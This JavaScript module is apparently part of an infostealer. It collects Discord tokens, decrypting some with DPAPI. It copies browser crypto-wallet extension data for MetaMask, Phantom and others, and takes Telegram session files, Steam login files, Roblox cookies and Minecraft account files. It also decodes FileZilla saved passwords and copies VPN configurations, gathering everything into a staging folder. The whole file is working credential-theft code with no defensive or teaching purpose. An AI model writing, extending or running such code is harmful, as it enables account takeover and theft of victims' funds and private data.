import fs from "fs-extra";
import path from "path";
import { EXTRA_PATHS } from "./paths.js";
import { copy, copyLimited, write, bump, log, safeName } from "./util.js";
import { dpapiDecrypt } from "./win32.js";

const ROOT = "Principal Data/_others";

const WALLET_IDS = {
  "nkbihfbeogaeaoehlefnkodbefgpgknn": "MetaMask",
  "bfnaelmomeimhlpmgjnjophhpkkoljpa": "Phantom",
  "hnfanknocfeofbddgcijnmhnfnkdnaad": "Coinbase",
  "egjidjbpglichdcondbcbdnbeeppgdph": "Trust Wallet",
  "fhbohimaelbohpjbbldcngcnapndodjp": "Binance",
  "dmkamcknogkgcdfhhbddcghachkejeap": "Keplr",
  "acmacodkjbdgmoleebolmdjonilkdbch": "Rabby",
  "jlhmfgmfgeifomenelglieieghnjghma": "WalletConnect",
  "pdadjkfkgcafgbceimcpbkalnfnepbn": "KardiaChain",
  "aodkkagnadcbobfpggfnjeongemjbjca": "OKX Wallet",
  "ibnejdfjmmkpcnlpebklmnkoeoihofec": "TronLink",
  "aeachknmefphepccionboohckonoeemg": "Coin98",
  "djclckkglechooblngghdinmeemkbgci": "Sui Wallet"
};

async function discord() {
  for (const dir of EXTRA_PATHS.discord) {
    if (!fs.existsSync(dir)) continue;
    const ld = path.join(dir, "Local Storage", "leveldb");
    if (!fs.existsSync(ld)) continue;
    const found = new Set();
    for (const f of await fs.readdir(ld).catch(() => [])) {
      if (!/\.(ldb|log)$/.test(f)) continue;
      const buf = await fs.readFile(path.join(ld, f)).catch(() => null);
      if (!buf) continue;
      const s = buf.toString("latin1");
      for (const m of s.matchAll(/dQw4w9WgXcQ:([A-Za-z0-9+/=]{40,})/g)) {
        try {
          found.add(dpapiDecrypt(Buffer.from(m[1], "base64").subarray(1)).toString());
        } catch {}
      }
      for (const m of s.matchAll(/[\w-]{24,28}\.[\w-]{6}\.[\w-]{25,110}/g)) found.add(m[0]);
    }
    if (found.size) {
      await write(`${ROOT}/Discord/${safeName(path.basename(dir))}.txt`, [...found].join("\n"));
      bump("tokens", found.size);
    }
  }
}

async function wallets() {
  const bases = [];
  for (const b of ["Google/Chrome", "Google/Chrome Beta", "Microsoft/Edge", "BraveSoftware/Brave-Browser", "Vivaldi", "Yandex/YandexBrowser"]) {
    bases.push(path.join(process.env.LOCALAPPDATA, b, "User Data"));
  }
  for (const base of bases) {
    for (const e of await fs.readdir(base, { withFileTypes: true }).catch(() => [])) {
      if (!e.isDirectory()) continue;
      for (const [id, name] of Object.entries(WALLET_IDS)) {
        const src = path.join(base, e.name, "Local Extension Settings", id);
        if (!fs.existsSync(src)) continue;
        await copyLimited(`${ROOT}/Wallets/${name}/${safeName(e.name)}`, src, { maxTotalBytes: 6e6 });
        bump("wallets");
      }
    }
  }
  for (const dir of EXTRA_PATHS.wallets) {
    if (!fs.existsSync(dir)) continue;
    await copyLimited(`${ROOT}/Wallets/Desktop/${safeName(path.basename(dir))}`, dir, {
      maxTotalBytes: 5e6,
      exclude: ["Cache", "GPUCache", "logs", "Logs"]
    });
  }
}

async function apps() {
  const tdata = path.join(process.env.APPDATA, "Telegram Desktop", "tdata");
  if (fs.existsSync(tdata)) {
    for (const f of await fs.readdir(tdata).catch(() => [])) {
      if (f === "user_data" || f === "emoji" || f === "dumps") continue;
      const p = path.join(tdata, f);
      const st = await fs.stat(p).catch(() => null);
      if (!st) continue;
      if (st.isFile() && st.size <= 2e6) await copy(`${ROOT}/Telegram/${f}`, p);
      else if (st.isDirectory()) await copyLimited(`${ROOT}/Telegram/${f}`, p, { maxTotalBytes: 2e6 });
    }
  }

  for (const dir of EXTRA_PATHS.steam) {
    if (!fs.existsSync(dir)) continue;
    for (const f of await fs.readdir(dir).catch(() => [])) {
      if (/^(config\.vdf|loginusers\.vdf|ssfn.*)$/i.test(f)) await copy(`${ROOT}/Steam/${f}`, path.join(dir, f));
    }
  }

  const rb = path.join(process.env.LOCALAPPDATA, "Roblox", "LocalStorage", "RobloxCookies.dat");
  if (fs.existsSync(rb)) await copy(`${ROOT}/Roblox/RobloxCookies.dat`, rb);

  for (const f of ["launcher_accounts.json", "launcher_profiles.json"]) {
    const p = path.join(process.env.APPDATA, ".minecraft", f);
    if (fs.existsSync(p)) await copy(`${ROOT}/Minecraft/${f}`, p);
  }

  for (const f of ["recentservers.xml", "sitemanager.xml"]) {
    const p = path.join(process.env.APPDATA, "FileZilla", f);
    if (!fs.existsSync(p)) continue;
    await copy(`${ROOT}/FileZilla/${f}`, p);
    const txt = await fs.readFile(p, "utf8").catch(() => "");
    const hits = [...txt.matchAll(/<Pass encoding="base64">([^<]+)</g)].map((m) => Buffer.from(m[1], "base64").toString());
    if (hits.length) await write(`${ROOT}/FileZilla/${f}.decoded.txt`, hits.join("\n"));
  }

  for (const dir of EXTRA_PATHS.vpn) {
    if (fs.existsSync(dir)) await copyLimited(`${ROOT}/VPN/${safeName(path.basename(dir))}`, dir, { maxTotalBytes: 3e6 });
  }
}

export async function collectExtra() {
  await discord();
  await wallets();
  await apps();
}